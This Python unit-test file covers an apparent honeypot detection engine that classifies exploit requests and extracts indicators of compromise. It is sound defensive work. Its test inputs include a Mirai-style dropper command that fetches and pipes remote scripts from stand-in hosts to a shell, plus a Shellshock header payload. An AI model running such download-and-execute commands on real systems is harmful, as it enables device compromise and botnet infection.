import json
import unittest

from request import Request
from detection.engine import Engine, load_rules
from detection.iocs import extract_iocs
from detection.rules.rule import Rule, Route, Extract, Resp, Sample, ANY


class Exploding(Rule):
    name = 'exploding_test_rule'

    def parse_request(self, request):
        raise RuntimeError('boom')


class Matching(Rule):
    name = 'matching_test_rule'
    cve = 'CVE-0000-0001'
    routes = (Route(ANY, prefix='/x', extract=Extract('query', 'c')),)


class EngineTest(unittest.TestCase):

    def test_failing_rule_does_not_stop_the_scan(self):
        engine = Engine([Exploding(), Matching()])
        detections = engine.scan(Request('GET', '/x?c=id'))
        by_rule = {d['rule']: d for d in detections}
        self.assertEqual(by_rule['exploding_test_rule']['veredict'], 'ERROR')
        self.assertIn('boom', by_rule['exploding_test_rule']['error'])
        self.assertEqual(by_rule['matching_test_rule']['command'], 'id')
        self.assertEqual(by_rule['matching_test_rule']['exploit_ref'], 'CVE-0000-0001')

    def test_unknown_fallback_is_never_none(self):
        engine = Engine([Matching()])
        detections = engine.scan(Request('GET', '/nothing', dst_port=8080))
        self.assertEqual(len(detections), 1)
        self.assertEqual(detections[0]['rule'], 'unknown')
        self.assertEqual(detections[0]['veredict'], 'UNKNOWN')
        self.assertEqual(detections[0]['port'], 8080)

    def test_discarded_paths(self):
        detections = Engine([]).scan(Request('GET', '/favicon.ico'))
        self.assertEqual(detections[0]['veredict'], 'DISCARD')

    def test_records_are_json_serializable(self):
        engine = Engine()
        for rule in engine.rules:
            for sample in rule.samples:
                for detection in engine.scan(sample.build()):
                    detection.pop('response_text', None)
                    json.dumps(detection)

    def test_port_filter(self):
        class PortBound(Matching):
            name = 'port_bound_test_rule'
            ports = (52869,)

        engine = Engine([PortBound()])
        self.assertEqual(engine.scan(Request('GET', '/x?c=id', dst_port=80))[0]['rule'], 'unknown')
        self.assertEqual(engine.scan(Request('GET', '/x?c=id', dst_port=52869))[0]['rule'], 'port_bound_test_rule')

    def test_iocs_attached_to_records(self):
        engine = Engine([Matching()])
        detection = engine.scan(Request('GET', '/x?c=wget+http%3A%2F%2F203.0.113.5%2Fa.sh'))[0]
        self.assertEqual(detection['iocs']['urls'], ['http://203.0.113.5/a.sh'])

    def test_load_rules_is_sorted_and_excludes_unknown(self):
        names = [rule.name for rule in load_rules()]
        self.assertEqual(names, sorted(names))
        self.assertNotIn('unknown', names)


class RuleFormatTest(unittest.TestCase):

    def test_extract_sources(self):
        request = Sample('POST', '/a/%252e%252e/b?q=1+2', body='{"k": ["x", {"v": "exec(\'id\')"}]}',
                         headers={'Cookie': 'SESSID=abc; other=1', 'X-Cmd': '() { :; }; echo hi'}).build()
        self.assertEqual(Extract('query', 'q').apply(request), '1 2')
        self.assertEqual(Extract('json', r"exec\('(.*?)'\)").apply(request), 'id')
        self.assertEqual(Extract('cookie', 'SESSID').apply(request), 'abc')
        self.assertEqual(Extract('header:X-Cmd', r'\};\s*(.*)').apply(request), 'echo hi')
        self.assertEqual(Extract('unquoted_path', r'/a/(\.\.)/').apply(request), '..')
        self.assertIsNone(Extract('body', r'nomatch(.*)').apply(request))

    def test_field_regex_falls_back_to_whole_value(self):
        request = Request('GET', '/?country=plain')
        self.assertEqual(Extract('query', 'country', regex=r'\$\((.*)\)').apply(request), 'plain')

    def test_base64_decode(self):
        request = Request('GET', '/?system=aWQ')  # 'id' without padding
        self.assertEqual(Extract('query', 'system', decode='base64').apply(request), 'id')

    def test_invalid_extract_is_rejected(self):
        with self.assertRaises(ValueError):
            Extract('nowhere', 'x')
        with self.assertRaises(ValueError):
            Extract('form')

    def test_route_matchers(self):
        request = Request('post', '/cgi-bin/a.cgi?x=1')
        self.assertTrue(Route('POST', path='/cgi-bin/a.cgi').matches(request))
        self.assertTrue(Route(('GET', 'POST'), prefix='/cgi-bin/a.cgi?x').matches(request))
        self.assertTrue(Route(ANY, regex=r'a\.cgi\?x=\d').matches(request))
        self.assertTrue(Route(ANY, when=lambda r: r.query['x'] == ['1']).matches(request))
        self.assertFalse(Route('GET', path='/cgi-bin/a.cgi').matches(request))
        self.assertFalse(Route(ANY, path='/cgi-bin/a.cgi', contains='zzz').matches(request))

    def test_response_and_defaults(self):
        class WithResponse(Rule):
            name = 'with_response_test_rule'
            cve = ('CVE-0000-0002', 'CVE-0000-0003')
            routes = (Route('GET', path='/r', response=Resp(201, b'', {'X-A': 'b'})),)

        report = WithResponse().parse_request(Request('GET', '/r'))
        self.assertEqual((report.response_code, report.response_text, report.response_headers),
                         (201, b'', {'X-A': 'b'}))
        self.assertEqual(WithResponse.exploit_ref, 'CVE-0000-0002, CVE-0000-0003')
        self.assertEqual(WithResponse.title, 'CVE-0000-0002, CVE-0000-0003')


class IocsTest(unittest.TestCase):

    def test_mirai_style_command(self):
        iocs = extract_iocs('cd /tmp; /bin/busybox wget http://203.0.113.5:8080/x.mips; '
                            'tftp -g -r y 198.51.100.7; curl -O https://evil.example/a.sh|sh')
        self.assertEqual(iocs['urls'], ['http://203.0.113.5:8080/x.mips', 'https://evil.example/a.sh'])
        self.assertEqual(iocs['hosts'], ['203.0.113.5:8080', '198.51.100.7'])
        self.assertEqual(iocs['tools'], ['busybox', 'wget', 'tftp', 'curl'])

    def test_ignores_invalid_ips_and_versions(self):
        self.assertEqual(extract_iocs('echo 999.1.1.1 and 1.2.3.4.5'), {})


if __name__ == '__main__':
    unittest.main()
